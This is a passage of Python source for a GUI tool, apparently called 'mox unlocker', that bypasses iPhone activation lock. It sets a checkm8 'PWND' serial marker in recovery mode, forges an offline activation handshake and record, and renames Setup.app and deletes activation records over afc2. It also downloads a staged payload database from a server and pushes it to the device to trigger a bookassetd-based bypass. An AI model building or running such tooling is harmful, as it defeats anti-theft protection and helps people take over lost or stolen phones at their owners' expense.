        self.log(f"[*] SIM: {sim or 'not readable — wifi-only or no SIM inserted'}")

    @QtCore.pyqtSlot()
    def _on_home(self):
        self.Intro.hide()
        self.HomePage.show()

    @QtCore.pyqtSlot(str, str, str)
    def _on_info(self, title: str, message: str, button_text: str):
        self.messageTitle.setText(title)
        self.messageContent.setText(message)
        self.closePopup.setText(button_text)
        self.InfoNotification.show()
        self.InfoNotification.raise_()

    @QtCore.pyqtSlot(str)
    def _on_loading(self, message: str):
        if message:
            self.loadingText.setText(message)
            self.LoadingNotification.show()
            self.LoadingNotification.raise_()
        else:
            self.LoadingNotification.hide()

    @QtCore.pyqtSlot(str, str)
    def _on_button(self, text: str, state: str):
        if state == "":
            text_mixed, text_pathb = "UNLOCK MIXED", "PATH B"
        else:
            text_mixed = text_pathb = text
        for button, label in (
            (self.activateButton, text_mixed),
            (self.pathBButton, text_pathb),
        ):
            button.setText(label)
            button.setProperty("state", state)
            button.setEnabled(state == "")
            style = button.style()
            style.unpolish(button)
            style.polish(button)

    @QtCore.pyqtSlot()
    def _on_unlock_started(self):
        self.activateButton.hide()
        self.pathBButton.hide()
        self.progressFrame.setFixedWidth(0)
        self.pbFrame.show()
        self.pbFrame.raise_()

    @QtCore.pyqtSlot(bool)
    def _on_unlock_finished(self, success: bool):
        self._unlock_running = False
        if not success:
            self.pbFrame.hide()
            self.activateButton.show()
            self.pathBButton.show()
            self._on_button("", "")

    def _shimmer_tick(self):
        self._shimmer_x += 5 * self._shimmer_dir
        if self._shimmer_x >= 350:
            self._shimmer_x = 350
            self._shimmer_dir = -1
        elif self._shimmer_x <= 0:
            self._shimmer_x = 0
            self._shimmer_dir = 1
        self.pb1.move(self._shimmer_x, 0)

    # ----------------------------------------------------------- discovery

    def read_device(self, cfg: dict) -> Optional[dict]:
        exe = resolve_tool(cfg, "ideviceinfo")
        if not exe:
            return None
        code, out, _ = run_cmd(cfg, [exe], timeout=10)
        if code != 0 or "ERROR:" in out or "No device found" in out:
            return None
        info = {}
        for line in out.splitlines():
            if ": " in line:
                key, value = line.split(": ", 1)
                info[key.strip()] = value.strip()
        return info if "ProductType" in info else None

    def _search_loop(self):
        cfg = load_config()
        missing_logged = False
        while not self._stop.is_set():
            try:
                if not resolve_tool(cfg, "ideviceinfo"):
                    if not missing_logged:
                        self.log(
                            f"[*] ideviceinfo not found — // FILL: drop "
                            f"{cfg['tools'].get('ideviceinfo', 'ideviceinfo.exe')} into "
                            f"{APP_DIR / cfg.get('tool_dir', 'bin')} or set tools.ideviceinfo in config.json"
                        )
                        self.sig_intro_status.emit("Toolchain missing")
                        missing_logged = True
                    time.sleep(2)
                    continue
                info = self.read_device(cfg)
                if not info:
                    self.sig_intro_status.emit("Searching for devices...")
                    time.sleep(1.5)
                    continue

                self.sig_intro_status.emit("Device connected!")
                self.sig_device.emit(info)
                time.sleep(0.5)

                self.sig_intro_status.emit("Checking for updates...")
                self.log("[*] Checking for updates...")
                self._check_update(cfg)
                self.sig_home.emit()

                self.log("[*] #### WARNING! ####")
                self.log(
                    "[*] Before activating, make sure that the device is connected to the "
                    "SAME WI-FI NETWORK as the computer. Also make sure that you have "
                    "disabled DNS, Proxy, VPN, etc."
                )
                self._compat_check(cfg, info)
                break
            except RuntimeError:
                return  # window destroyed mid-emit

    def _check_update(self, cfg: dict):
        url = cfg.get("update_check_url", "")
        if is_fill(url):
            self.log("[*] Update check skipped (update_check_url not set).")
            return
        try:
            data = json.loads(http_get(cfg, url).decode("utf-8", "replace"))
            server_version = float(data.get("version", 0))
            if server_version > VERSION:
                self.log(f"[*] Update available! [v{VERSION} ==> v{server_version}]")
                self.sig_info.emit(
                    "Update Available!",
                    f"A new version of mox unlocker {server_version} is available!",
                    "Okay",
                )
            else:
                self.log("[*] No updates found!")
        except Exception as exc:
            self.log(f"[*] Error checking for updates! {exc}")

    def _compat_check(self, cfg: dict, info: dict):
        api = cfg.get("api_url", "")
        version = info.get("ProductVersion", "-")
        if is_fill(api):
            self.sig_device_info.emit(f"iOS Version: {version}, not checked")
            self.log("[*] api_url not configured — // FILL: set api_url in config.json to run the compatibility check.")
            return
        query = (
            f"?prd={info.get('ProductType', '')}&guid=GUID&sn=SN&ver={version}"
        )
        try:
            data = json.loads(http_get(cfg, api + query).decode("utf-8", "replace"))
            supported = bool(data.get("success"))
        except Exception:
            supported = False
        if supported:
            self.sig_device_info.emit(f"iOS Version: {version}, Supported")
            self.sig_info.emit("Status", "Your device is supported!", "Close")
        else:
            self.sig_device_info.emit(f"iOS Version: {version}, Unsupported")
            self.sig_button.emit("Unsupported.", "off")
            self.sig_info.emit("Status", "Your device is unsupported!", "Close")

    # ------------------------------------------------------- device actions

    def restart_device(self, cfg: dict) -> bool:
        self.log("[*] Rebooting device...")
        code = 1
        pym3 = resolve_tool(cfg, "pymobiledevice3")
        if pym3:
            code, _, _ = run_cmd(cfg, [pym3, "restart"], timeout=30)
        if code != 0:
            diad = resolve_tool(cfg, "idevicediagnostics")
            if not diad:
                return False
            code, _, _ = run_cmd(cfg, [diad, "restart"], timeout=30)
        return code == 0

    def wait_for_device(self, cfg: dict, timeout: int = 65) -> bool:
        start = time.time()
        while time.time() - start < timeout:
            info = self.read_device(cfg)
            if info:
                self.log("[*] Device connected!")
                time.sleep(cfg["timeouts"].get("post_connect_delay", 12))
                return True
            time.sleep(4)
        self.log("[*] Device did not reconnected!")
        return False

    def afc(self, cfg: dict, *args, timeout: Optional[int] = None):
        pym3 = resolve_tool(cfg, "pymobiledevice3")
        if not pym3:
            return 1, "", "pymobiledevice3 not found"
        return run_cmd(cfg, [pym3, "afc", *args], timeout=timeout)

    def reboot_and_wait(self, cfg: dict) -> bool:
        if not self.restart_device(cfg):
            code, _, _ = (1, "", "")
            diad = resolve_tool(cfg, "idevicediagnostics")
            if diad:
                code, _, _ = run_cmd(cfg, [diad, "restart"], timeout=30)
            if code != 0:
                self.log("[*] Reboot failed! Skipping...")
                return False
        deadline = cfg["timeouts"].get("reboot_wait", 300)
        waited = 0
        while waited < deadline:
            time.sleep(5)
            waited += 5
            if self.read_device(cfg):
                self.log("[*] Device reconnected!")
                time.sleep(10)
                return True
        return False

    def find_guid(self, cfg: dict) -> Optional[str]:
        attempts = int(cfg["timeouts"].get("max_guid_attempts", 3))
        for attempt in range(1, attempts + 1):
            self.log(f"[*] Attempt {attempt} / {attempts}")
            if not (self.restart_device(cfg) and self.wait_for_device(cfg)):
                self.log("[*] Could not connect to device!")
                return None
            with tempfile.TemporaryDirectory() as tmpdir:
                archive = Path(tmpdir) / "logs"
                self.log("[*] Collecting device logs ...")
                pym3 = resolve_tool(cfg, "pymobiledevice3")
                if not pym3:
                    self.log("[*] Log collection failed! pymobiledevice3 not found")
                    return None
                code, _, err = run_cmd(
                    cfg,
                    [pym3, "syslog", "collect", str(archive)],
                    timeout=cfg["timeouts"].get("syslog_collect", 180),
                )
                if code != 0:
                    self.log(f"[*] Log collection failed! {err}")
                    if attempt < attempts:
                        time.sleep(10)
                    continue
                trace = archive / "logdata.LiveData.tracev3"
                if not trace.is_file():
                    self.log("[*] tracev3 file not found!")
                    continue
                guid = scan_tracev3(trace)
                if guid:
                    self.log("[*] GUID Found!")
                    return guid
                self.log("[*] Could not get GUID!")
                if attempt < attempts:
                    time.sleep(10)
        self.log("[*] Error while searching GUID!")
        return None

    # ------------------------------------------------------------- unlock

    def start_unlock(self, mode: str = "mixed"):
        if self._unlock_running:
            return
        self._unlock_mode = mode
        self._unlock_running = True
        self.sig_unlock_started.emit()
        threading.Thread(target=self._unlock_pipeline, daemon=True).start()

    def get_stage_urls(self, cfg: dict, prd: str, guid: str, sn: str):
        api = cfg["api_url"]
        url = f"{api}?prd={prd}&guid={guid}&sn={sn}&ver={self.ios_ver}"
        try:
            data = json.loads(http_get(cfg, url).decode("utf-8", "replace"))
        except Exception:
            return None, None, None
        if not data.get("success"):
            return None, None, None
        links = data.get("links", {})
        return (
            links.get("step1_fixedfile"),
            links.get("step2_bldatabase"),
            links.get("step3_final"),
        )

    def ping_server(self, cfg: dict, prd: str, guid: str, sn: str) -> bool:
        url = f"{cfg['api_url']}?prd={prd}&guid={guid}&sn={sn}&ver={self.ios_ver}"
        try:
            data = json.loads(http_get(cfg, url).decode("utf-8", "replace"))
            return bool(data.get("success"))
        except Exception:
            return False

    def _unlock_pipeline(self):
        cfg = load_config()
        ok = False
        try:
            if self._unlock_mode == "pathb":
                self.log("[*] === PATH B: session activation only ===")
                ok = self._run_signal(cfg)
                self.log("[*] PATH B result: " + ("OK" if ok else "FAILED"))
            else:
                self.log("[*] === MIXED: signal stage first (SIM preserved), file stage as fallback ===")
                signal_ok = self._run_signal(cfg)
                self.log("[*] MIXED signal stage: " + ("OK" if signal_ok else "FAILED"))
                file_ok = False
                if signal_ok:
                    self.log("[*] MIXED: session activation active — SIM preserved, file stage not needed")
                elif is_fill(cfg.get("api_url", "")):
                    self.log("[*] MIXED: api_url not configured — file stage skipped // FILL: set api_url in config.json")
                    self.log("[*] MIXED: both stages failed")
                else:
                    file_ok = self._run_unlock_file(cfg)
                    self.log("[*] MIXED file stage: " + ("OK" if file_ok else "FAILED"))
                    if file_ok:
                        self.log("[*] MIXED: file bypass active — SIM will NOT work, run PATH B for working SIM")
                    else:
                        self.log("[*] MIXED: both stages failed")
                ok = signal_ok or file_ok
        except Exception as exc:
            self.log(f"[*] Error while activating your device! {exc}")
            ok = False
        finally:
            try:
                self.sig_unlock_finished.emit(ok)
            except RuntimeError:
                pass  # window destroyed while pipeline was running

    # ---------------------------------------------------------- Path B stage

    def _log_dfu_instructions(self):
        self.log("[*] SIGNAL: put the device into DFU mode:")
        self.log("[*]   1. USB connected, power the device off completely")
        self.log("[*]   2. quick-press Volume Up, then Volume Down")
        self.log("[*]   3. hold Side button until the screen goes black")
        self.log("[*]   4. hold Side + Volume Down 5s, release Side, keep Volume Down 10s")
        self.log("[*]   the screen must stay black (no Apple logo)")

    def _run_signal(self, cfg: dict) -> bool:
        self.log("[*] SIGNAL: Path B session activation (iOS 12 - 26.1)")
        info = self.read_device(cfg)
        version = (info or {}).get("ProductVersion", "")
        if info and version:
            if not is_signal_supported(version):
                self.log(
                    f"[*] SIGNAL: iOS {version} is above 26.1 — Apple removed the offline "
                    "session path from mobileactivationd; signal stage skipped"
                )
                return False
            self.log(f"[*] SIGNAL: iOS {version} within supported range")
        else:
            self.log("[*] SIGNAL: iOS version unreadable — session stage will fail honestly on 26.2+")
        self.sig_progress.emit(10)
        self._log_dfu_instructions()

        try:
            facts = self._signal_identity_phase(cfg)
        except Exception as exc:
            self.log(f"[*] SIGNAL: USB stage error: {exc}")
            self.log(
                f"[*] SIGNAL: // FILL: drop libusb-1.0.dll into "
                f"{APP_DIR / cfg.get('tool_dir', 'bin')} (DFU/recovery backend)"
            )
            return False
        if facts is None:
            return False

        info = self.read_device(cfg) or info or {}
        self.sig_progress.emit(40)
        try:
            return asyncio.run(self._signal_session_async(cfg, facts, info, version))
        except Exception as exc:
            self.log(f"[*] SIGNAL: session stage error: {exc}")
            return False

    def _signal_identity_phase(self, cfg: dict) -> Optional[dict]:
        """Steps 1-3: DFU -> recovery, PWND serial marker, reboot to normal."""
        timeouts = cfg["timeouts"]
        bin_dir = str(APP_DIR / cfg.get("tool_dir", "bin"))
        os.environ["PATH"] = bin_dir + os.pathsep + os.environ.get("PATH", "")

        from pymobiledevice3.irecv import IRecv

        rec = None
        try:
            rec = IRecv(is_recovery=True, timeout=3.0)
        except Exception:
            rec = None

        facts = None
        if rec is None:
            self.log("[*] SIGNAL 1/10: waiting for DFU mode...")
            deadline = time.time() + timeouts.get("signal_dfu", 90)
            dfu = _find_irecv(False, deadline)
            if dfu is None:
                self.log("[*] SIGNAL: DFU mode not detected — signal stage aborted")
                return None
            facts = {
                "ecid": dfu.ecid,
                "chip_id": dfu.chip_id,
                "hardware_model": dfu.hardware_model,
                "product_type": dfu.product_type,
            }
            self.log("[*] SIGNAL 1/10: DFU found — DFU_ABORT -> recovery")
            try:
                dfu.ctrl_transfer(0x21, 6, 0, 0, b"", 1000)
            except Exception as exc:
                self.log(f"[*] SIGNAL: DFU_ABORT failed: {exc}")
            try:
                dfu._close()
            except Exception:
                pass
            rec = _find_irecv(True, time.time() + timeouts.get("signal_recovery", 60))
            if rec is None:
                self.log("[*] SIGNAL: device did not enter recovery mode")
                return None
            self.log("[*] SIGNAL 1/10: recovery mode detected")
        else:
            self.log("[*] SIGNAL 1/10: device already in recovery mode")
            facts = {
                "ecid": rec.ecid,
                "chip_id": rec.chip_id,
                "hardware_model": rec.hardware_model,
                "product_type": rec.product_type,
            }

        # Step 2: PWND marker via iBoot setenv
        current = ""
        try:
            current = rec.serial_number or ""
        except Exception:
            current = ""
        if not current:
            try:
                env = rec.getenv("serial-number")
                if env:
                    current = bytes(env).decode("utf-8", "replace").strip("\x00")
            except Exception:
                current = ""
        self.log(f"[*] SIGNAL 2/10: serial: {current or '<unreadable>'}")

        if "PWND:" in current:
            self.log("[*] SIGNAL 2/10: PWND marker already present")
        else:
            if not current:
                self.log("[*] SIGNAL: cannot read serial — identity step aborted")
                try:
                    rec._close()
                except Exception:
                    pass
                return None
            modified = current + " PWND:[checkm8]"
            try:
                rec.send_command(f"setenv serial-number {modified}")
                self.log("[*] SIGNAL 2/10: setenv serial-number ok")
            except Exception as exc:
                self.log(f"[*] SIGNAL: setenv failed: {exc}")
                try:
                    rec._close()
                except Exception:
                    pass
                return None
            try:
                rec.send_command("saveenv")
                self.log("[*] SIGNAL 2/10: saveenv ok")
            except Exception:
                self.log("[*] SIGNAL: saveenv unsupported (in-session only), continuing")

            verified = None  # None = unreadable, True/False = read back
            try:
                env = rec.getenv("serial-number")
                if env is not None:
                    verified = b"PWND:" in bytes(env)
            except Exception:
                verified = None
            if verified is None:
                try:
                    rb = rec.serial_number or ""
                    if rb:
                        verified = "PWND:" in rb
                except Exception:
                    verified = None
            if verified is False:
                self.log("[*] SIGNAL: marker read-back FAILED — identity step aborted")
                try:
                    rec._close()
                except Exception:
                    pass
                return None
            self.log("[*] SIGNAL 2/10: " + ("marker verified" if verified else "marker read-back unconfirmed, continuing"))

        # Step 3: reboot to normal iOS
        self.log("[*] SIGNAL 3/10: rebooting to normal iOS...")
        try:
            rec.reboot()
        except Exception as exc:
            self.log(f"[*] SIGNAL: reboot command failed: {exc}")
        try:
            rec._close()
        except Exception:
            pass

        deadline = time.time() + timeouts.get("signal_normal", 120)
        info = None
        while time.time() < deadline:
            info = self.read_device(cfg)
            if info:
                break
            time.sleep(3)
        if not info:
            self.log("[*] SIGNAL: device did not come back in normal mode")
            return None
        self.log("[*] SIGNAL 3/10: normal mode, lockdownd available")
        self.sig_progress.emit(35)
        return facts

    async def _signal_session_async(self, cfg: dict, facts: dict, info: dict, version: str) -> bool:
        """Steps 4-10: session info -> offline handshake -> record -> activate -> verify."""
        from pymobiledevice3.lockdown import create_using_usbmux
        from pymobiledevice3.services.afc import AfcService
        from pymobiledevice3.services.mobile_activation import MobileActivationService
        from requests.structures import CaseInsensitiveDict

        self.log("[*] SIGNAL: accept the Trust dialog on the device if it appears")
        lockdown = await create_using_usbmux(pair_timeout=60.0)
        try:
            # Step 4: cellular detection
            imei = ""
            meid = ""
            try:
                imei = await lockdown.get_value(key="InternationalMobileEquipmentIdentity") or ""
            except Exception:
                pass
            try:
                meid = await lockdown.get_value(key="MobileEquipmentIdentifier") or ""
            except Exception:
                pass
            if imei or meid:
                self.log(f"[*] SIGNAL 4/10: cellular hardware present (IMEI {imei or '-'}, MEID {meid or '-'})")
            else:
                self.log("[*] SIGNAL 4/10: no IMEI/MEID readable — wifi-only or unreadable")

            sim_before = ""
            try:
                sim_before = await lockdown.get_value(key="kSIMStatus") or ""
            except Exception:
                pass
            if sim_before:
                self.log(f"[*] SIGNAL 4/10: SIM status before = {sim_before}")

            udid = lockdown.udid or ""
            if not udid:
                try:
                    udid = await lockdown.get_value(key="UniqueDeviceID") or ""
                except Exception:
                    udid = ""

            # Step 5: session info
            self.log("[*] SIGNAL 5/10: requesting session info...")
            svc = MobileActivationService(lockdown)
            session = await svc.create_activation_session_info()
            if "HandshakeRequestMessage" not in session:
                self.log("[*] SIGNAL: no HandshakeRequestMessage — iOS 26.2+ removed this path")
                return False

            # Step 6: offline drmHandshake
            self.log("[*] SIGNAL 6/10: offline drmHandshake (local response)")
            handshake = build_offline_handshake(session, udid)
            handshake_with_bb = dict(handshake)
            handshake_with_bb["BasebandWaitCount"] = 90

            # Step 7: activation info
            self.log("[*] SIGNAL 7/10: creating activation info (BasebandWaitCount=90)")
            await svc.create_activation_info_with_session(plistlib.dumps(handshake_with_bb))
            self.sig_progress.emit(60)

            # Step 8: record + activate
            self.log("[*] SIGNAL 8/10: extracting certificates...")
            certs = {}

            async def grab(target_key, source_key, domain=None):
                try:
                    value = await lockdown.get_value(key=source_key, domain=domain)
                except Exception:
                    value = None
                blob = cert_blob_from_value(value)
                if blob:
                    certs[target_key] = blob

            await grab("DeviceCertificate", "DeviceCertificate")
            for source in ("AccountTokenCertificate", "ActivationStateDeadline", "CertificateChain"):
                if "AccountTokenCertificate" in certs:
                    break
                await grab("AccountTokenCertificate", source)
            await grab("UniqueDeviceCertificate", "UniqueDeviceCertificate",
                       domain="com.apple.mobile.activation")

            ecid = facts.get("ecid")
            chip_id = facts.get("chip_id")
            hw_model = facts.get("hardware_model") or ""
            try:
                if ecid is None:
                    ecid = await lockdown.get_value(key="UniqueChipID")
                if not hw_model:
                    hw_model = await lockdown.get_value(key="HardwareModel") or ""
            except Exception:
                pass
            if ecid is None or chip_id is None:
                self.log("[*] SIGNAL: missing ECID/ChipID — cannot build record")
                return False

            record = build_a12_record(
                {
                    "imei": imei,
                    "meid": meid,
                    "serial": info.get("SerialNumber", ""),
                    "udid": udid,
                    "product_type": info.get("ProductType") or facts.get("product_type", ""),
                },
                certs,
                ecid,
                chip_id,
                hw_model,
            )
            self.log("[*] SIGNAL 8/10: submitting record (SessionMode=true, SEP fields empty)")
            await svc.activate_with_session(
                plistlib.dumps(record), CaseInsensitiveDict(handshake)
            )
            self.sig_progress.emit(80)

            # Step 9: deletescript cleanup (afc2 is jailbreak-only — best effort)
            self.log("[*] SIGNAL 9/10: cleanup...")
            try:
                afc2 = AfcService(lockdown, service_name="com.apple.afc2")
                if await afc2.exists("/Applications/Setup.app"):
                    await afc2.rename("/Applications/Setup.app", "/Applications/Setup.app.bak")
                    self.log("[*] SIGNAL: Setup.app -> Setup.app.bak")
                for directory in (
                    "/var/root/Library/Lockdown/activation_records",
                    "/var/mobile/Library/mad/activation_records",
                ):
                    try:
                        if await afc2.exists(directory):
                            for name in await afc2.listdir(directory):
                                if name in (".", ".."):
                                    continue
                                await afc2._remove(f"{directory}/{name}")
                    except Exception:
                        pass
                tmp = Path(tempfile.gettempdir()) / "mox_purplebuddy.plist"
                tmp.write_text(PURPLEBUDDY_XML, encoding="utf-8")
                await afc2.push(
                    str(tmp),
                    "/private/var/mobile/Library/Preferences/com.apple.purplebuddy.plist",
                    progress_bar=False,
                )
                tmp.unlink(missing_ok=True)
                self.log("[*] SIGNAL: purplebuddy SetupDone=true")
            except Exception as exc:
                self.log(f"[*] SIGNAL: afc2 cleanup skipped (non-fatal): {exc}")

            # Step 10: verify
            self.log("[*] SIGNAL 10/10: verifying activation state...")
            state = await svc.state()
            self.log(f"[*] SIGNAL: activation state = {state}")
            if state == "Activated":
                self.log("[*] SIGNAL: PASSED — device activated, cellular preserved")
                sim_after = ""
                try:
                    sim_after = await lockdown.get_value(key="kSIMStatus") or ""
                except Exception:
                    pass
                if sim_after and sim_before and sim_after == sim_before:
                    self.log(f"[*] SIGNAL: SIM preserved — {sim_after}")
                elif sim_after:
                    self.log(f"[*] SIGNAL: SIM status after = {sim_after} (before = {sim_before or '?'})")
                else:
                    self.log("[*] SIGNAL: SIM status unreadable after activation — verify dialer/signal on the device")
                self.sig_progress.emit(100)
                return True
            self.log("[*] SIGNAL: FAILED — device is not activated")
            return False
        finally:
            try:
                lockdown.close()
            except Exception:
                pass

    def _run_unlock_file(self, cfg: dict) -> bool:
        self.log("[*] Process started!")

        info = self.read_device(cfg)
        if not info:
            self.log("[*] Failed to connect to device!")
            return False
        self.log("[*] Successfully connected to device!")
        sim_before = info.get("kSIMStatus") or info.get("SIMStatus") or ""
        self.log(f"[*] SIM before file stage: {sim_before or 'not readable'}")
        self.log("[*] Starting GUID search... This may take a few minutes...")
        self.sig_progress.emit(20)

        args = self.cli_args
        only_find = "--only-find-guid" in args
        custom = next((a for a in args if UUID_RE.match(a)), None)

        if custom:
            guid = custom.upper()
            self.log("[*] Detected custom GUID!")
            self.log(f"[*] Using GUID: {guid}")
        else:
            guid = self.find_guid(cfg)

        self.log(f"[*] GUID: {guid}")

        if not guid:
            self.log("[*] Could not get GUID! ")
            self.log("[*] Erase your device using Apple Configurator and then try again.")
            return False

        if only_find:
            self.log("[*] only-find-guid mode — stopping before activation.")
            return False

        prd = info.get("ProductType", "")
        sn = info.get("SerialNumber", "")

        self.sig_loading.emit("Checking server availability...")
        time.sleep(0.5)
        reachable = False
        if not is_fill(cfg.get("api_url", "")):
            reachable = self.ping_server(cfg, prd, guid, sn)
        self.sig_loading.emit("")
        time.sleep(0.2)

        if not reachable:
            self.log("[*] There is no connection to the server! The server may not be available in your country.")
            self.log("[*] // FILL: set api_url in config.json to your payload server endpoint.")
            self.sig_info.emit("Status", "Server is not available!", "Close")
            return False

        self.log("[*] Requesting payload...")
        stage1_url, stage2_url, stage3_url = self.get_stage_urls(cfg, prd, guid, sn)
        if not stage1_url or not stage2_url or not stage3_url:
            self.log("[*] Failed to get URLs from server!")
            return False

        self.sig_progress.emit(30)
        self.log("[*] Pre-loading payload...")
        for stage_name, stage_url in (("stage1", stage1_url),
                                      ("stage2", stage2_url),
                                      ("stage3", stage3_url)):
            temp_file = APP_DIR / f"temp_{stage_name}"
            if not http_download(cfg, stage_url, temp_file):
                self.log("[*] Failed to pre-load!")
                return False
            temp_file.unlink(missing_ok=True)
            time.sleep(1)

        self.sig_progress.emit(50)
        self.log("[*] Downloading files...")
        local_db = APP_DIR / "downloads.28.sqlitedb"
        local_db.unlink(missing_ok=True)
        if not http_download(cfg, stage3_url, local_db):
            self.log("[*] Failed to download payload!")
            return False

        self.sig_progress.emit(55)
        self.log("[*] Validating downloaded files...")
        try:
            conn = sqlite3.connect(str(local_db))
            try:
                res = conn.execute(
                    "SELECT count(*) FROM sqlite_master WHERE type='table' AND name='asset'"
                )
                if res.fetchone()[0] == 0:
                    raise Exception("Invalid DB - no asset table found")
                res = conn.execute("SELECT COUNT(*) FROM asset")
                if res.fetchone()[0] == 0:
                    raise Exception("Invalid DB - no records in asset table")
                self.log("[*] Database validated.")
                conn.execute("SELECT pid, url, local_path FROM asset")
                self.log("[*] Please wait...")
            finally:
                conn.close()
        except Exception:
            self.log("[*] Invalid database!")
            return False

        self.sig_progress.emit(65)
        self.log("[*] Uploading payload...")
        target = "/Downloads/downloads.28.sqlitedb"
        self.afc(cfg, "rm", target)
        code, _, err = self.afc(cfg, "push", str(local_db), target, timeout=120)
        if code != 0:
            self.log(f"[*] Error while uploading! {err}")
            return False
        self.log("[*] Uploaded!")
        self.log("[*] Payload successfully deployed!")

        self.sig_progress.emit(75)
        self.log("[*] Cleaning up files and scanning for old files ...")
        for old_file in (
            "/iTunes_Control/iTunes/iTunesMetadata.plist",
            "/Books/asset.epub",
            "/iTunes_Control/iTunes/iTunesMetadata.plist.ext",
        ):
            code, _, _ = self.afc(cfg, "rm", old_file)
            if code == 0:
                self.log(f"[*] Deleted old {old_file.rsplit('/', 1)[-1]} !")
            else:
                self.log("[*] Old file not found, continuing ...")

        for wal_file in (
            "/Downloads/downloads.28.sqlitedb-wal",
            "/Downloads/downloads.28.sqlitedb-shm",
        ):
            code, _, err = self.afc(cfg, "rm", wal_file)
            if code == 0:
                self.log("[*] Removed files!")
            elif "ENOENT" not in err and "No such file" not in err:
                self.log("[*] Error while removing files. Skipping...")
            else:
                self.log(f"[*] {wal_file} not present!")

        self.sig_progress.emit(80)
        self.log("[*] Rebooting device...")
        if not self.reboot_and_wait(cfg):
            self.log("[*] Reboot failed! Skipping...")

        self.log("[*] Waiting 50s for iTunesMetadata.plist...")
        for _ in range(10):
            time.sleep(5)

        src = "/iTunes_Control/iTunes/iTunesMetadata.plist"
        dst_books = "/Books/iTunesMetadata.plist"

        self.log("[*] Copying files...")
        if self._afc_copy(cfg, src, dst_books):
            self.log("[*] Successfully copied!")
            self.sig_progress.emit(89)
        else:
            self.log("[*] iTunesMetadata.plist not found!")
            self.log(
                "[*] Make sure that the device is connected to the SAME WI-FI NETWORK "
                "as the computer"
            )
            self.log("[*] Error while activating your device!")
            return False

        self.log("[*] Rebooting...")
        if not self.reboot_and_wait(cfg):
            self.log("[*] Reboot failed! Skipping...")

        self.sig_progress.emit(90)
        self.log("[*] Copying files...")
        if self._afc_copy(cfg, dst_books, src):
            self.log("[*] Successfully copied files!")
        else:
            self.log("[*] Failed to copy files!")

        self.log("[*] Waiting 15s for bookassetd...")
        self.sig_progress.emit(96)
        time.sleep(40)

        self.log("[*] Rebooting...")
        self.reboot_and_wait(cfg)

        self.sig_progress.emit(100)
        time.sleep(4)
        end_info = self.read_device(cfg) or {}
        sim_after = end_info.get("kSIMStatus") or end_info.get("SIMStatus") or ""
        if sim_after and sim_before and sim_after == sim_before:
            self.log(f"[*] SIM unchanged after file stage: {sim_after}")
        elif sim_after:
            self.log(f"[*] SIM after file stage: {sim_after} (before = {sim_before or '?'})")
        self.log("[*] Done! Activate your device as usual.")
        self.sig_info.emit("Done!", "Activate your device as usual.", "Close")
        return True

    def _afc_copy(self, cfg: dict, src_path: str, dst_path: str) -> bool:
        tmp = Path(tempfile.gettempdir()) / "mox_plist_copy.tmp"
        code, _, _ = self.afc(cfg, "pull", src_path, str(tmp), timeout=60)
        if code != 0 or not tmp.is_file() or tmp.stat().st_size == 0:
            tmp.unlink(missing_ok=True)
            return False
        code2, _, _ = self.afc(cfg, "push", str(tmp), dst_path, timeout=60)
        tmp.unlink(missing_ok=True)
        return code2 == 0

    # -------------------------------------------------------------- misc

    def closeEvent(self, event):
        self._stop.set()
        if hasattr(self, "_shimmer_timer"):
            self._shimmer_timer.stop()
        thread = getattr(self, "_search_thread", None)
        if thread is not None and thread.is_alive():
            thread.join(timeout=4)
        super().closeEvent(event)


def main():
    if sys.platform == "win32":
        try:
            ctypes.windll.shcore.SetProcessDpiAwareness(0)
        except Exception:
            pass
    app = QtWidgets.QApplication(sys.argv)
    app.setStyle("Fusion")
    app.setStyleSheet(STYLESHEET)
    app.setFont(QtGui.QFont("Segoe UI", 10))
    window = MoxMainWindow(argv=sys.argv[1:])
    window.show()
    sys.exit(app.exec_())


if __name__ == "__main__":
    main()
